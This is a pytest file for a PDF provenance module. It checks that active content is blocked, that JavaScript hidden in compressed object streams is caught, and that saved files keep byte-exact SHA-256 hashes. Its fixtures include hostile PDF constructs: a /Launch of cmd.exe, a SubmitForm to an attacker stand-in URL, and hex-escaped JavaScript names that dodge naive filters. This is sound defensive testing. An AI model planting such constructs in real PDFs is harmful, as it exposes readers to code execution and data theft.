"""Tests for read-only PDF active-content blocking and immutable SHA-256 preservation."""

from __future__ import annotations

import zlib
from pathlib import Path

import pytest

from app.documents.provenance import (
    PDF_CONTENT_SECURITY_POLICY,
    inspect_pdf_active_content,
    save_immutable_pdf,
    sha256_bytes,
    validate_pdf_bytes,
)


def _minimal_pdf(body: bytes) -> bytes:
    return b"%PDF-1.7\n1 0 obj\n" + body + b"\nendobj\n%%EOF\n"


@pytest.mark.parametrize(
    "payload",
    [
        b"<< /Type /Catalog /Names << /JavaScript 2 0 R >> >>",
        b"<< /S /JS /JS (app.alert(1)) >>",
        b"<< /S /J#53 /Java#53cript (app.alert(1)) >>",
        b"<< /S /Launch /F (cmd.exe) >>",
        b"<< /Subtype /RichMedia >>",
        b"<< /S /SubmitForm /F (https://attacker.invalid/steal) >>",
        b"<< /S /ImportData /F (evil.fdf) >>",
        b"<< /AcroForm << /XFA 5 0 R >> >>",
        b"<< /OpenAction << /S /URI /URI (https://attacker.invalid/) >> >>",
        b"<< /AA << /O << /S /GoToR /F (secret.pdf) >> >> >>",
    ],
)
def test_blocks_active_and_executable_pdf_constructs(payload: bytes) -> None:
    pdf = _minimal_pdf(payload)
    assert inspect_pdf_active_content(pdf)
    with pytest.raises(ValueError, match="PDF_ACTIVE_CONTENT_FORBIDDEN"):
        validate_pdf_bytes(pdf)


def test_blocks_javascript_hidden_inside_flatedecode_objstm() -> None:
    inner = b"2 0 << /S /JavaScript /JS (app.alert(1)) >>"
    compressed = zlib.compress(inner)
    pdf = (
        b"%PDF-1.7\n"
        b"1 0 obj\n"
        b"<< /Type /ObjStm /Filter /FlateDecode /N 1 /First 4 /Length "
        + str(len(compressed)).encode("ascii")
        + b" >>\nstream\n"
        + compressed
        + b"\nendstream\nendobj\n%%EOF\n"
    )
    assert "/JavaScript" in inspect_pdf_active_content(pdf)
    with pytest.raises(ValueError, match="PDF_ACTIVE_CONTENT_FORBIDDEN"):
        validate_pdf_bytes(pdf)


def test_allows_benign_openaction_goto_and_preserves_ocr_hidden_text_and_metadata(
    tmp_path: Path,
) -> None:
    # Includes benign /OpenAction /GoTo, PDF metadata (/Author), and invisible OCR layer (3 Tr).
    pdf = (
        b"%PDF-1.7\n"
        b"1 0 obj\n<< /Type /Catalog /OpenAction << /S /GoTo /D [0 /Fit] >> >>\nendobj\n"
        b"2 0 obj\n<< /Author (Bo Tu phap) /Producer (LibreOffice) >>\nendobj\n"
        b"3 0 obj\n<< /Length 42 >>\nstream\n"
        b"BT 3 Tr (Dieu 1. Pham vi dieu chinh) Tj ET\nendstream\nendobj\n"
        b"4 0 obj\n<< /Subtype /Image /Length 12 >>\nstream\n/JS /Launch\nendstream\nendobj\n"
        b"%%EOF\n"
    )
    assert inspect_pdf_active_content(pdf) == ()
    original_hash = sha256_bytes(pdf)
    saved = save_immutable_pdf(pdf, tmp_path)
    # Exact byte preservation: immutable SHA-256 and metadata/OCR layer untouched.
    assert saved.sha256 == original_hash
    assert saved.path.read_bytes() == pdf


def test_real_evaluation_pdfs_pass_active_content_scan() -> None:
    corpus_dir = Path(__file__).resolve().parents[2] / "evaluation" / "corpus_public_real"
    if not corpus_dir.is_dir():
        pytest.skip("Real evaluation PDF corpus not present")
    pdfs = sorted(corpus_dir.rglob("*.pdf"))
    if not pdfs:
        pytest.skip(
            "Real evaluation PDFs are not committed (*.pdf is ignored by .gitignore)"
        )
    for pdf_path in pdfs:
        data = pdf_path.read_bytes()
        assert inspect_pdf_active_content(data) == (), f"Unexpected finding in {pdf_path.name}"
        validate_pdf_bytes(data)


def test_pdf_csp_header_blocks_scripts_while_allowing_self_embed() -> None:
    assert "script-src 'none'" in PDF_CONTENT_SECURITY_POLICY
    assert "default-src 'none'" in PDF_CONTENT_SECURITY_POLICY
    assert "frame-ancestors 'self'" in PDF_CONTENT_SECURITY_POLICY
